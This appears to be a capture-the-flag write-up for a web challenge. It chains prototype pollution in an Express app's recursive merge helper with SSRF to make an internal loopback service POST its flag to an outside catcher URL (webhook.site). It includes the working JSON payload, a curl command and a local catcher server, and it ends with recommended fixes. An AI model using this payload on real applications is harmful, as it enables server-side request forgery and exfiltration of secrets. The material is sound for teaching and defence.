# Alphactf — "Alerty" (Web, 500 pts)

> Alerty is a small app. You write an alert, and it sends the alert to a
> Discord chat. The team says the app does nothing else.

A small Express app that takes a Discord webhook URL and posts a formatted
alert to it. The obvious question is: what happens if the "Discord webhook"
is not actually Discord?

The flag:

```
Alphactf{pr0t0_p0llut10n_d37a5da5e614502e}
```

---

## 1. Looking at the source

The archive contained one zip and a pretty small Node app:

```
alerty/
├── app/
│   ├── app.js
│   ├── package.json
│   ├── public/
│   └── views/
├── flagsvc/
│   └── index.js
├── Dockerfile
└── start.sh
```

This already tells a story: there is a second service called `flagsvc`.

`start.sh` is the important part:

```sh
#!/bin/sh
# Internal flag service: loopback only, the only process that sees FLAG.
node /app/flagsvc/index.js &
# Public web app: started without FLAG in its environment.
exec env -u FLAG node /app/app/app.js
```

So the web app does **not** have the flag in its environment. A second process
does, but it only listens on `127.0.0.1:6767`.

That immediately suggests an SSRF: make the web app talk to the flag service.

---

## 2. The flag service

`flagsvc/index.js` is tiny:

```js
const PORT = 6767;
const FLAG = process.env.FLAG || 'Alphactf{fake_flag}';

const server = http.createServer((req, res) => {
    if (req.method === 'POST') {
        const remoteUrl = req.headers['x-remote'];

        if (remoteUrl) {
            try {
                const parsedUrl = new URL(remoteUrl);
                const client = parsedUrl.protocol === 'https:' ? https : http;

                const options = {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'text/plain',
                        'Content-Length': Buffer.byteLength(FLAG)
                    }
                };

                const remoteReq = client.request(remoteUrl, options, () => {});

                remoteReq.on('error', (err) => {});
                remoteReq.write(FLAG);
                remoteReq.end();

            } catch (error) {}
        } else {
            // no x-remote :)
        }
    }

    res.writeHead(200, { 'Content-Type': 'text/plain' });
    res.end('OK\n');
});
```

So the flag service is basically an exfiltration primitive. If we can send it
a `POST` with:

```http
x-remote: https://our-catcher.example/
```

it will POST the flag to that URL.

The problem is that the app itself does not let us set arbitrary headers. It
only does this:

```js
await fetch(webhookUrl, {
    method: 'POST',
    body: payload
});
```

We control the URL, but not the headers.

---

## 3. First idea: SSRF straight to the flag service

The first thing we tried was simply pointing `webhookUrl` at the internal
service:

```
webhookUrl=http://127.0.0.1:6767/
```

That does reach the flag service, but without `x-remote` it takes the
`else` branch and does nothing. The service still answers `OK`, so the app
renders a success message, but no flag is sent anywhere.

We needed a way to add a header to the app's `fetch` request.

---

## 4. Dead end: header injection through the URL

The next thought was URL/header injection. Maybe a newline or encoded CRLF in
`webhookUrl` could smuggle an `x-remote` header into the HTTP request:

```
http://127.0.0.1:6767/%0d%0ax-remote:...
```

This did not work. Node's `URL` parser and the HTTP client reject or encode
control characters in the path, and the header still has to be a real header
on the request object. We do not control that object.

So we went back to the app code.

---

## 5. The actual bug: `deepMerge`

`app.js` creates the alert like this:

```js
const AlertProto = {
    toString() {
        return `[${this.severity}] ${this.title}: ${this.message}`;
    },
};

function deepMerge(target, source) {
    for (const key of Object.keys(source)) {
        if (typeof source[key] === 'object' && source[key] !== null) {
            if (!target[key]) target[key] = {};
            deepMerge(target[key], source[key]);
        } else {
            target[key] = source[key];
        }
    }
    return target;
}

app.post('/alert', async (req, res) => {
    const { title, message, severity, webhookUrl } = req.body;

    if (!title || !message || !severity || !webhookUrl) {
        return res.status(400).render('home', {
            error: 'All fields (title, message, severity, webhookUrl) are required.',
        });
    }

    const alert = Object.create(AlertProto);
    deepMerge(alert, req.body);
    alert.createdAt = new Date().toISOString();
    ...
```

The key line is:

```js
deepMerge(alert, req.body);
```

`req.body` is completely attacker-controlled. `deepMerge` walks every key and
recurses into nested objects. It does not skip dangerous keys such as
`__proto__`, `constructor`, or `prototype`.

That is prototype pollution.

---

## 6. Why the form-encoded attempt failed

Express is configured with both parsers:

```js
app.use(express.urlencoded({ extended: true }));
app.use(express.json());
```

`express.urlencoded({ extended: true })` uses `qs`. We first tried the normal
PHP-style pollution payloads:

```
__proto__[headers][x-remote]=http://...
constructor[prototype][headers][x-remote]=http://...
```

But modern `qs` blocks these keys. When parsed, the payload comes back as
either an empty object or a flat literal key:

```js
qs.parse('__proto__[headers][x-remote]=http://x') // {}
qs.parse('constructor[prototype][headers][x-remote]=http://x') // {}
```

No pollution through the form body.

So the interesting parser is the JSON one.

---

## 7. JSON keeps `constructor` and `prototype`

`express.json()` uses `JSON.parse`. Unlike `qs`, `JSON.parse` happily gives us
own properties called `constructor` and `prototype`:

```js
JSON.parse('{"constructor":{"prototype":{"headers":{"x-remote":"..."}}}}')
```

produces a normal object tree, not a blocked one.

Now follow `deepMerge(alert, req.body)`.

The important part is that `alert` was created with:

```js
const alert = Object.create(AlertProto);
```

so it inherits from `AlertProto`, which inherits from `Object.prototype`.

When `deepMerge` processes our body, it eventually reaches:

```js
target['constructor']
```

On our `alert` object, `constructor` is inherited and resolves to the `Object`
constructor function. It is truthy, so the code does **not** replace it. It
recurses:

```js
deepMerge(Object, { prototype: { headers: { ... } } })
```

Then:

```js
target['prototype'] // Object.prototype, truthy
```

and recurses again:

```js
deepMerge(Object.prototype, { headers: { 'x-remote': '...' } })
```

At this point `Object.prototype.headers` does not exist, so `deepMerge` creates
it:

```js
Object.prototype.headers = {
    'x-remote': 'https://our-catcher.example/'
};
```

We have polluted `Object.prototype` globally inside the Node process.

---

## 8. How that becomes a request header

Now look at the `fetch` call again:

```js
await fetch(webhookUrl, {
    method: 'POST',
    body: payload
});
```

Inside `node-fetch`, the request constructor does:

```js
const headers = new Headers(init.headers || input.headers || {});
```

`init` is the options object `{ method: 'POST', body: payload }`. It does not
have its own `headers` property, but it inherits from `Object.prototype`.
Because we just polluted `Object.prototype.headers`, `init.headers` is now our
attacker-controlled object.

`new Headers({ 'x-remote': '...' })` copies the own enumerable properties of
that object, and the request is sent with:

```http
x-remote: https://our-catcher.example/
```

That is exactly what the flag service wants.

---

## 9. Putting the payload together

We need to satisfy the app's required fields:

* `title`
* `message`
* `severity`
* `webhookUrl`

Then we add the pollution keys:

```json
{
  "title": "x",
  "message": "y",
  "severity": "INFO",
  "webhookUrl": "http://127.0.0.1:6767/",
  "constructor": {
    "prototype": {
      "headers": {
        "x-remote": "https://webhook.site/<our-token>"
      }
    }
  }
}
```

We sent this as `application/json`:

```bash
curl -sS -k -X POST 'https://<instance>/alert' \
  -H 'Content-Type: application/json' \
  --data-binary '{
    "title":"x",
    "message":"y",
    "severity":"INFO",
    "webhookUrl":"http://127.0.0.1:6767/",
    "constructor":{
      "prototype":{
        "headers":{
          "x-remote":"https://webhook.site/<our-token>"
        }
      }
    }
  }'
```

The request flow becomes:

```
Internet
   |
   | POST /alert (JSON)
   v
Alerty web app
   |
   | deepMerge -> Object.prototype.headers = { x-remote: catcher }
   |
   | fetch("http://127.0.0.1:6767/")
   v
flag service (127.0.0.1:6767)
   |
   | sees x-remote, POSTs FLAG to it
   v
webhook.site / our catcher
```

---

## 10. Local reproduction

Before touching the remote instance, we reproduced the whole chain locally.

We started the flag service with a fake flag:

```bash
FLAG='Alphactf{testflag}' node flagsvc/index.js
```

Then the web app on another port, without `FLAG` in its environment:

```bash
PORT=38181 env -u FLAG node app.js
```

And a tiny catcher:

```python
from http.server import BaseHTTPRequestHandler, HTTPServer

class H(BaseHTTPRequestHandler):
    def do_POST(self):
        n = int(self.headers.get('Content-Length', '0'))
        body = self.rfile.read(n)
        print('CATCHER POST', self.path, dict(self.headers), body, flush=True)
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b'ok')

HTTPServer(('127.0.0.1', 38182), H).serve_forever()
```

Sending the JSON payload to the local app produced:

```
CATCHER POST / {
  'Content-Type': 'text/plain',
  'Content-Length': '18',
  'Host': '127.0.0.1:38182',
  'Connection': 'keep-alive'
} b'Alphactf{testflag}'
```

So the full chain worked locally.

---

## 11. Running it against the instance

The challenge note says the instance can reach the internet, so we created a
temporary `webhook.site` token and used its URL as the `x-remote` target.

We sent the same JSON payload to:

```
https://web-alerty-<id>.challs.alphabit.club:9092/alert
```

The app returned HTTP 200 with the normal "success" page. A couple of seconds
later, the catcher received:

```
POST https://webhook.site/<token>
Content-Type: text/plain

Alphactf{pr0t0_p0llut10n_d37a5da5e614502e}
```

Flag:

```
Alphactf{pr0t0_p0llut10n_d37a5da5e614502e}
```

---

## 12. Summary

The challenge is a nice example of two small mistakes composing into a full
compromise:

1. **Unsafe recursive merge** — `deepMerge` trusts attacker-controlled keys and
   reaches into `constructor.prototype`.
2. **Confused deputy via inherited options** — `node-fetch` reads
   `init.headers`, and because options are plain objects, polluting
   `Object.prototype.headers` injects a header into the outgoing request.

The "alert to Discord" functionality was indeed the only feature, but it let
the app send a request to `127.0.0.1:6767` with an attacker-chosen
`x-remote` header. The internal service did the rest.

### Fixes

* Never merge raw user input into objects. Use an allow-list of fields
  (`title`, `message`, `severity`, `webhookUrl`) and copy them explicitly.
* Reject or skip `__proto__`, `constructor`, and `prototype` in recursive
  merge helpers.
* Do not let users choose arbitrary webhook destinations; validate against an
  allow-list of Discord hosts.
* Keep the flag service authenticated with a secret the web app does not have,
  not just loopback-bound.
